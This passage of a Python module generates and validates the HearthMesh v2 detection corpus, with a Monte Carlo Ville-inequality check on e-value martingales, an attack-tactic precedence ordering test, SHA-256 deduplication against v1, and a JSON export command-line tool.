def _sample_null_e(rng: random.Random) -> float:
    """Draw a valid non-negative null e-value with exact E[e] <= 1.0 under H0.

    Uses a calibrated unit-mean lognormal(sigma=0.75, mu=-0.5*sigma^2) which produces
    realistic heavy-tailed benign spikes (occasional e > 5) while satisfying E[e] = 1.
    """
    sigma = 0.75
    mu = -0.5 * sigma * sigma
    return math.exp(rng.gauss(mu, sigma))


def run_ville_and_precedence_mc(
    *,
    trials: int = 10_000,
    steps: int = 6,
    seed: int = 20261227,
    mode: str = "convex_betting",
) -> dict[str, Any]:
    """Run 10,000-trial H0 Monte Carlo Ville inequality & forward-vs-reverse precedence test."""
    rng = random.Random(seed)
    hit_20 = 0
    hit_385 = 0
    sum_final_e = 0.0
    cap_e = math.exp(PER_PLANE_LOG_CAP)

    for _ in range(trials):
        m = {p: 1.0 for p in ALL_PLANES}
        max_e = 1.0
        for _step in range(steps):
            for p in ALL_PLANES:
                e_t = _sample_null_e(rng)
                if mode == "convex_betting":
                    # Valid test martingale increment with beta=BETA_FWD under H0 (E[inc] <= 1)
                    raw_inc = 1.0 + BETA_FWD * (min(e_t, 50.0) - 1.0)
                    m[p] = min(cap_e, max(0.0, m[p] * raw_inc))
                else:
                    # Naive additive/unattenuated union (M2_NAIVE_UNION) — violates Ville!
                    if e_t > 1.3:
                        m[p] = min(cap_e, m[p] * e_t)
            if mode == "convex_betting":
                e_mix = convex_mixture_e_value(m)
            else:
                # Naive unattenuated product + additive bonus
                prod = 1.0
                for v in m.values():
                    prod *= v
                e_mix = prod + 0.75 * sum(max(0.0, v - 1.0) for v in m.values())
            if e_mix > max_e:
                max_e = e_mix
        sum_final_e += e_mix
        if max_e >= 20.0:
            hit_20 += 1
        if max_e >= 38.5:
            hit_385 += 1

    alpha_20 = hit_20 / trials
    alpha_385 = hit_385 / trials
    mean_final_e = sum_final_e / trials

    # Forward-vs-reverse causal precedence ordering check (200 chains)
    fwd_beats_rev = 0
    chains = (
        (TAC_RECON, TAC_CREDENTIAL, TAC_EXFIL_C2),
        (TAC_INITIAL_ACCESS, TAC_EXECUTION, TAC_PERSISTENCE),
        (TAC_EXECUTION, TAC_DEFENSE_EVASION, TAC_IMPACT),
        (TAC_INITIAL_ACCESS, TAC_DEFENSE_EVASION, TAC_CREDENTIAL),
    )
    total_pairs = 200
    for i in range(total_pairs):
        seq = chains[i % len(chains)]
        e_vals = (2.8, 3.2, 3.0)
        if mode == "convex_betting":
            m_fwd = 1.0
            for idx, tac in enumerate(seq):
                beta = BETA_FWD if (idx > 0 and is_forward_precedence(seq[idx - 1], tac)) else BETA_REV
                m_fwd = sequential_betting_update(m_fwd, e_vals[idx], beta)
            rev = tuple(reversed(seq))
            m_rev = 1.0
            for idx, tac in enumerate(rev):
                beta = BETA_FWD if (idx > 0 and is_forward_precedence(rev[idx - 1], tac)) else BETA_REV
                m_rev = sequential_betting_update(m_rev, e_vals[idx], beta)
            if m_fwd > m_rev:
                fwd_beats_rev += 1
        else:
            # Order-blind naive fusion treats fwd == rev identically
            pass

    ville_ok = (alpha_20 <= 0.05) and (alpha_385 <= 0.026)
    order_frac = fwd_beats_rev / total_pairs
    return {
        "trials": trials,
        "steps": steps,
        "mode": mode,
        "alpha_hat_20": round(alpha_20, 5),
        "alpha_hat_38_5": round(alpha_385, 5),
        "mean_final_e": round(mean_final_e, 4),
        "ville_bound_ok": ville_ok,
        "fwd_gt_rev_frac": round(order_frac, 4),
    }


def _load_v1_digests() -> tuple[set[str], set[str]]:
    """Load v1 scenario digests programmatically for disjointness proof."""
    v1_dir = Path(__file__).resolve().parents[2] / "hearthmesh_v1" / "corpus"
    v1_file = v1_dir / "mesh_corpus.py"
    if not v1_file.is_file():
        return set(), set()
    inserted = False
    if str(v1_dir) not in sys.path:
        sys.path.insert(0, str(v1_dir))
        inserted = True
    try:
        import mesh_corpus as v1  # type: ignore
        v1_full: set[str] = set()
        v1_ev: set[str] = set()
        for sc in v1.build_threat_scenarios() + v1.build_benign_twins():
            v1_full.add(sc.digest_sha256())
            core = [
                {
                    "ts_ns": e.ts_ns,
                    "plane": e.plane,
                    "tactic": e.tactic,
                    "e_value": round(e.e_value, 4),
                    "pid": e.pid,
                    "cause_key": e.cause_key,
                }
                for e in sc.events
            ]
            v1_ev.add(hashlib.sha256(json.dumps(core, sort_keys=True).encode("utf-8")).hexdigest())
        return v1_full, v1_ev
    finally:
        if inserted and str(v1_dir) in sys.path:
            sys.path.remove(str(v1_dir))


def corpus_manifest_v2() -> dict[str, Any]:
    """Build SHA-256 deduplicated manifest and disjointness proof vs HearthMesh v1."""
    threats = build_threat_scenarios_v2()
    twins = build_benign_twins_v2()
    adv = build_adversarial_checks_v2()
    fuzz = build_fuzz_probes_v2()

    seen_full: set[str] = set()
    seen_ev: set[str] = set()
    digests: dict[str, str] = {}
    for sc in threats + twins:
        df = sc.digest_sha256()
        de = sc.events_only_digest_sha256()
        if df in seen_full:
            raise AssertionError(f"Duplicate v2 full digest: {sc.scenario_id}")
        if de in seen_ev:
            raise AssertionError(f"Duplicate v2 event-structure digest: {sc.scenario_id}")
        seen_full.add(df)
        seen_ev.add(de)
        digests[sc.scenario_id] = df

    v1_full, v1_ev = _load_v1_digests()
    overlap_full = seen_full & v1_full
    overlap_ev = seen_ev & v1_ev
    if overlap_full or overlap_ev:
        raise AssertionError(
            f"Corpus overlap with v1 detected! full={len(overlap_full)} ev={len(overlap_ev)}"
        )

    weights_sum = round(W_NULL + W_AVG + 6 * W_PAIR + W_PROD, 12)
    assert abs(weights_sum - 1.0) < 1e-12, f"Convex weights must sum to 1.0, got {weights_sum}"

    return {
        "schema_version": 2,
        "threat_count": len(threats),
        "benign_twin_count": len(twins),
        "adversarial_check_count": len(adv),
        "fuzz_probe_count": len(fuzz),
        "unique_digests": len(seen_full),
        "internal_duplicates": 0,
        "v1_reference_count": len(v1_full),
        "v1_full_digest_overlap": len(overlap_full),
        "v1_event_digest_overlap": len(overlap_ev),
        "convex_weights_sum": weights_sum,
        "digests": digests,
    }


def export_corpus_json(out_path: Path) -> dict[str, Any]:
    """Export canonical frozen JSON corpus with disjointness proof."""
    manifest = corpus_manifest_v2()
    payload = {
        "manifest": manifest,
        "constants": {
            "FIXED_MEMORY_BUDGET_BYTES": FIXED_MEMORY_BUDGET_BYTES,
            "MAX_CLUSTER_HOT": MAX_CLUSTER_HOT,
            "MAX_CLUSTER_COLD": MAX_CLUSTER_COLD,
            "MAX_CLUSTER_CONTRIB_PER_PID": MAX_CLUSTER_CONTRIB_PER_PID,
            "CLUSTER_TTL_NS": CLUSTER_TTL_NS,
            "HOP_ATTENUATION": HOP_ATTENUATION,
            "HOP_ATTENUATION_TAINTED": HOP_ATTENUATION_TAINTED,
            "PER_PLANE_LOG_CAP": PER_PLANE_LOG_CAP,
            "BETA_FWD": BETA_FWD,
            "BETA_REV": BETA_REV,
            "W_NULL": W_NULL,
            "W_AVG": W_AVG,
            "W_PAIR": W_PAIR,
            "W_PROD": W_PROD,
            "R1_V2": R1_V2,
            "R2_V2": R2_V2,
            "R3_V2": R3_V2,
            "R4_V2": R4_V2,
            "R1_V2_STRICT": R1_V2_STRICT,
            "R2_V2_STRICT": R2_V2_STRICT,
            "R3_V2_STRICT": R3_V2_STRICT,
            "R4_V2_STRICT": R4_V2_STRICT,
        },
        "threats": [s.to_json_dict() for s in build_threat_scenarios_v2()],
        "benign_twins": [s.to_json_dict() for s in build_benign_twins_v2()],
        "adversarial_checks": build_adversarial_checks_v2(),
        "fuzz_probes": build_fuzz_probes_v2(),
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return manifest


def main() -> int:
    parser = argparse.ArgumentParser(description="HearthMesh v2 canonical corpus generator & validator")
    parser.add_argument("--build-json", help="Export canonical JSON corpus to path")
    parser.add_argument("--mc-check", action="store_true", help="Also run 10,000-trial Ville MC check")
    args = parser.parse_args()

    if args.build_json:
        manifest = export_corpus_json(Path(args.build_json))
    else:
        manifest = corpus_manifest_v2()
    if args.mc_check:
        manifest["mc_convex_betting"] = run_ville_and_precedence_mc(mode="convex_betting")
    print(json.dumps(manifest, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
